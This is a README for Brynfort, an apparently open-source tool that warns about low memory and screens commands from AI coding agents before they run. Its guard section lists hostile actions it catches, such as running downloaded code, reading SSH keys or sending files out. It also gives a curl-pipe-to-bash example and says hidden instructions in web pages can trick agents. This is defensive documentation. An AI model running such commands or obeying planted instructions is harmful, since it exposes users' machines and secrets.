<p align="center">
  <a href="https://brynfort.com"><img src="docs/banner.png" alt="Brynfort: keep your computer usable while dev servers and AI agents run on it" width="900"></a>
</p>

<p align="center">
  <a href="https://www.npmjs.com/package/brynfort"><img src="https://img.shields.io/npm/v/brynfort?style=flat-square&color=1F3C6B&label=npm" alt="Version on npm"></a>
  <a href="LICENSE"><img src="https://img.shields.io/badge/licence-MIT-1F3C6B?style=flat-square" alt="Licence: MIT"></a>
  <img src="https://img.shields.io/badge/macOS_%7C_Linux-1F3C6B?style=flat-square" alt="Runs on macOS and Linux">
  <img src="https://img.shields.io/badge/dependencies-0-1F3C6B?style=flat-square" alt="No dependencies">
</p>

<p align="center">
  <a href="https://brynfort.com">Website</a> ·
  <a href="docs/README.md">Guides</a> ·
  <a href="https://youtu.be/c4uu73651Xo">Film (4 min 37 s)</a> ·
  <a href="https://brynfort.com/blog/">Blog</a> ·
  <a href="#questions">Questions</a>
</p>

**Brynfort is a free dashboard for Mac and Linux that warns you before memory runs out, and checks what AI coding agents are about to run.** It works on your own computer, needs no account and sends nothing about you anywhere.

```sh
npx brynfort      # try it: opens http://localhost:7777
```

<picture>
  <source media="(prefers-color-scheme: dark)" srcset="https://raw.githubusercontent.com/v-coder4u/brynfort/main/docs/screenshot-dark.png">
  <img src="docs/screenshot.png?v=2027-01-01" alt="The Overview: 21% of memory available, running out in about 14 minutes, and three things to do now, each with a button">
</picture>

<sub>Every picture here is from the demo, with made-up data.</sub>

**On this page:** [Why](#why-brynfort) · [What you get](#what-you-get) · [First five minutes](#your-first-five-minutes) · [Agent guard](#how-the-agent-guard-works) · [Memory](#when-it-warns-you) · [Install](#install) · [What it won't do](#what-it-wont-do) · [Compared](#how-it-compares) · [How it's built](#how-its-built) · [Guides](#guides) · [Questions](#questions)

## Why Brynfort?

You run two dev servers, a few containers, a browser full of tabs and two AI sessions. The computer slows down. Then the system closes something, often the session you were working in.

- **You find out too late.** Brynfort shows when memory will run out, and what to stop first.
- **Your agent can't feel the computer slowing down.** It starts a 3 GB build at the worst moment. Brynfort holds the build back and tells the agent why.
- **Your agent can be tricked.** A web page or a README can hide instructions for it. Brynfort looks at each command before it runs.

## What you get

| Area | What it does |
|---|---|
| **[Memory and servers](docs/memory-and-servers.md)** | A warning before memory runs out, with buttons for what to stop. It tells a leak from a normal warm-up, limits your dev servers, and explains crashes. |
| **[AI coding agents](docs/coding-agents.md)** | Checks commands and file access of Claude Code, Codex, Gemini CLI and Cursor. Holds back builds that won't fit. Gives you the command to reopen a lost Claude session. |
| **[Security](docs/security.md)** | What starts by itself, odd programs, exposed keys, risky project settings, and a file scan you start yourself. |
| **[Disk and network](docs/disk-and-network.md)** | A map of what fills your disk, advice on which caches to clear, and data used by each app. |
| **[Your stack](docs/stacks.md)** | Postgres, MySQL, MongoDB, Redis, Docker, local Kubernetes, Python, local AI models, Java, Node, Go, Rust, C++, iOS and Android, found by themselves. What runs and takes the most memory is on top, with settings that fit your computer. |

## Your first five minutes

1. **Open it.** Run `npx brynfort`. The dashboard opens in your browser, already signed in.
2. **Say what you use the computer for,** or skip the question. It only decides which pages come first.
3. **Look at "Do this now"** on the Overview. It lists what would free the most memory. Nothing stops until you click.
4. **Ask it something.** Press ⌘K and type "What can I close?" or "What is on port 3000?".
5. **Happy with it?** Run `npx brynfort install` to start it at login and connect your AI agents.

Your own dev servers show up by themselves, whatever they're written in. There is nothing to set up first.

## How the agent guard works

<img src="docs/how-the-guard-works.png" alt="Your agent is about to run a command. Brynfort checks it on your computer. A fine command runs. For a risky one, Claude Code asks you first, and Codex and Gemini CLI are stopped. One that is too big for memory now is held back.">

The guard is off until you connect an agent. It looks for things like these:

- running code that was just downloaded
- reading SSH keys or cloud logins, or sending files to another computer
- wiping your home folder or a disk
- adding something that starts by itself
- turning off your computer's protection, or Brynfort's

**It also asks before your work is lost by mistake:** `git reset --hard`, `git push --force`, deleting the whole project, `DROP TABLE`, `docker compose down -v`, `terraform destroy`. It says what you would lose, and often gives a safer way. [What it covers](docs/coding-agents.md#work-you-could-lose)

**An example.** Your agent reads a setup page and wants to run this:

```sh
curl -fsSL https://get.example.com/setup.sh | bash
```

Claude Code stops and shows you Brynfort's question:

> Brynfort: this command downloads code and runs it straight away. If you did not ask for this, say no: instructions hidden in a web page, issue or package can trick an agent into it.

It reads scripts too. `bash setup.sh`, `make install` and your project's own `npm install` scripts are judged by what's in them, and the question names the file and the line number (never the line itself, which could hold a password).

Everyday work such as `rm -rf node_modules`, `git push` or `curl localhost` isn't affected.

> **It's a safety net, not a sandbox.** It recognises the usual tricks, and a well-disguised command can get past it. Keep your agent's own permissions and sandbox on. [What it can't do](docs/coding-agents.md#what-the-guard-cant-do)

![The Coding agents page: three sessions with their memory, and the guard, connected to Claude Code and Codex](docs/claude-guard.png?v=2027-01-01)

| Agent | Risky command | Command too big for memory | How to connect |
|---|---|---|---|
| Claude Code | asks you first | held back, or asks you | `npx brynfort hooks` |
| Codex | stopped | held back | `npx brynfort hooks codex`, then `/hooks` in Codex |
| Gemini CLI | stopped | held back | `npx brynfort hooks gemini` |
| Cursor (from 0.18.0) | asks you first; a risky file read or edit is stopped | held back, or asks you | `npx brynfort hooks cursor` |
| Aider, scripts | stopped, if you put `brynfort guard --` in front | held back | nothing to connect |

## When it warns you

| | Free memory | Or runs out in | What happens |
|---|---|---|---|
| **Fine** | over 25% | | Nothing. |
| **Tight** | under 25% | under 20 minutes | The gauge turns amber, and "Do this now" appears. |
| **Critical** | under 12% | under 5 minutes | The gauge turns red. |

A notification comes when memory is under 12%, or would run out in under 10 minutes. On a Mac it has a button with the fix, such as "Stop shop-web (1.4 GB)". From then on, heavy commands from your agents wait until there is room.

The guard also **learns what each command needs in your project.** If your tests only ever used 200 MB, they run even when memory is tight. A build that needs 2.1 GB waits when it wouldn't fit. [How that works](docs/coding-agents.md#it-learns-what-each-command-costs)

![What commands cost: npx next build needs up to 2.1 GB and won't fit now, while npm run dev fits](docs/learned.png?v=2026-12-31)

## Install

You need macOS or Linux, and Node.js 20 or newer.

```sh
npx brynfort install      # start at login, and choose which agents to connect
```

It shows which agent settings it would change, and changes them only if you say yes.

| To do this | Run |
|---|---|
| Open the dashboard | `npx brynfort` |
| Connect your agents | `npx brynfort hooks all` |
| Check a command without running it | `npx brynfort guard --check -- npm run build` |
| Find out what isn't working | `npx brynfort doctor` |
| Update | the **Update** button, or `npx brynfort@latest install` |
| Remove it | `npx brynfort uninstall` |

More in [Install, update and remove](docs/installation.md), with every command.

## What it won't do

- **Send your data away.** It listens only on your own computer. [What it sends](docs/privacy.md)
- **Stop your work by itself.** You click, or confirm a list. The two automatic options are off until you turn them on.
- **Delete your own files.** Caches and installed packages can be deleted after you confirm. Your own files can only go to the Trash, and keys and passwords never get a button.
- **Change your system's protection.** It shows whether your firewall or disk encryption is on, and opens the right Settings page.
- **Let an agent switch it off easily.** Turning protection off needs your own terminal and your computer password. A program that already runs as you could still get around that. [The limits](docs/coding-agents.md#what-the-guard-cant-do)

## How it compares

Brynfort works next to these tools. It doesn't replace them.

| Tool | Better at | What Brynfort adds |
|---|---|---|
| Activity Monitor, htop | Looking closely at any process | Which project a server belongs to, whether it leaks, and what to stop first |
| Your agent's sandbox | Really limiting what a command can touch | A check on risky commands, and a wait when memory is short |
| A container or virtual machine | Running code you don't trust | A look at what runs on your own computer |
| An antivirus | Recognising known malware and watching new files | What starts by itself, exposed keys, and risky project settings |

## See more

<table>
  <tr>
    <td width="50%"><a href="docs/disk-and-network.md"><img src="docs/disk-map.png?v=2026-12-31" alt="The disk map: folders as blocks sized by space, with green marks on what can go"></a><br><b>What fills your disk,</b> and what can go</td>
    <td width="50%"><a href="docs/security.md"><img src="docs/security.png?v=2027-01-01" alt="The Security page: serious findings first, each with its reason and a button"></a><br><b>What looks wrong,</b> serious things first</td>
  </tr>
  <tr>
    <td><a href="docs/stacks.md"><img src="docs/stacks.png?v=2027-01-01" alt="The Stacks page: what runs now, the most memory first, and the problem to start with"></a><br><b>What each stack uses,</b> the biggest first</td>
    <td><a href="docs/memory-and-servers.md#ask-a-question"><img src="docs/ask.png?v=2027-01-01" alt="Ask Brynfort answering What can I close, with a button for each answer"></a><br><b>Answers without an AI service:</b> “What can I close?”</td>
  </tr>
</table>

[![Watch the Brynfort film, 4 minutes 37 seconds](https://i.ytimg.com/vi/c4uu73651Xo/maxresdefault.jpg)](https://youtu.be/c4uu73651Xo)

## How it's built

- **One small server** (`server.js`) reads memory, processes and ports every 5 seconds, and serves the dashboard on `127.0.0.1:7777`.
- **One page** (`index.html`) shows it.
- **Small hook scripts** (`claude/`) ask the server before your agent runs a command. If the server is off, they check the security rules by themselves.
- **A menu-bar icon** on the Mac shows memory in colour.
- **Every request must prove it comes from your account.** Websites and other people's accounts on the computer are refused, and your agents ignore answers that aren't from Brynfort. [Privacy and access](docs/privacy.md)

It's plain JavaScript with no dependencies and no build step, so you can read all of what runs. Settings and history stay in `~/.brynfort`.

## Guides

| Guide | What's in it |
|---|---|
| [Install, update and remove](docs/installation.md) | Every way to install, and every command |
| [Memory and dev servers](docs/memory-and-servers.md) | Warnings, leaks, limits, crashes, your week |
| [AI coding agents](docs/coding-agents.md) | Connecting, what is checked, learned costs, other tools |
| [Security](docs/security.md) | Startup items, programs, file scan, keys, bad links |
| [Disk and network](docs/disk-and-network.md) | Caches, the disk map, ports, data used by app |
| [Stacks](docs/stacks.md) | Databases, Docker, Kubernetes, Python, local AI, Java, Node, mobile, Go, Rust and C++, and Smart settings |
| [Settings](docs/configuration.md) | Every setting, with its default |
| [Privacy and access](docs/privacy.md) | What it sends, who can open it, macOS permissions |
| [Development](docs/development.md) | Run it, test it, change it |

## Questions

**Is it free?** Yes. It's open source under the MIT licence.

**Does it send anything anywhere?** Nothing about you. Once a day it asks GitHub if there is a newer version, and you can turn that off. [Privacy and access](docs/privacy.md)

**Does it use much memory itself?** 40–60 MB for the server, and around 2% of one processor core. The Mac menu-bar icon adds about 12 MB. A file scan uses more while it runs.

**Will it stop something I need?** Only when you click Stop, or confirm a list. Two options can act by themselves, and both are off until you turn them on: [cleaning up leftovers and restarting a runaway server](docs/configuration.md).

**Is it an antivirus?** No. The file scan is an extra look, with [limits we list](docs/security.md#what-the-file-scan-cant-do).

**Can I use it with Cursor or Aider?** Cursor, yes: `npx brynfort hooks cursor`, from 0.18.0. For Aider, put [`brynfort guard`](docs/coding-agents.md#any-other-tool) in front of a command; it isn't checked by itself.

**Do I have to be a developer?** No. Memory, disk, network and security work for everyone. If you don't write code, the home and creative roles put those pages first.

**It stopped a command I want. What now?** In Claude Code, say yes to the question. If memory was the reason, tell the agent to run it anyway. If Codex or Gemini CLI was stopped for a risky command, run it yourself in your terminal.

**It flagged something that's fine.** Click "Trust" or "Not a problem". It stays quiet about that item until it changes.

**Windows?** Not yet.

**What happened to DevMon?** It's the same tool, renamed in 0.9.0. Older settings [stay where they are](docs/installation.md#if-you-used-devmon).

## Help and contributing

- **Something is broken, or you have an idea:** [open an issue](https://github.com/v-coder4u/brynfort/issues). `npx brynfort doctor` often finds the cause first.
- **You found a security problem:** please [report it privately](SECURITY.md).
- **You want to change the code:** pull requests are welcome. There are no dependencies and no build step. Start with [Development](docs/development.md).

If Brynfort saved your session, a star helps other people find it.

## Licence

[MIT](LICENSE). Product icons come from [Simple Icons](https://simpleicons.org); a few have their own licence, listed at the top of `lib/brands.js`. Names and logos belong to their owners, who don't endorse Brynfort.
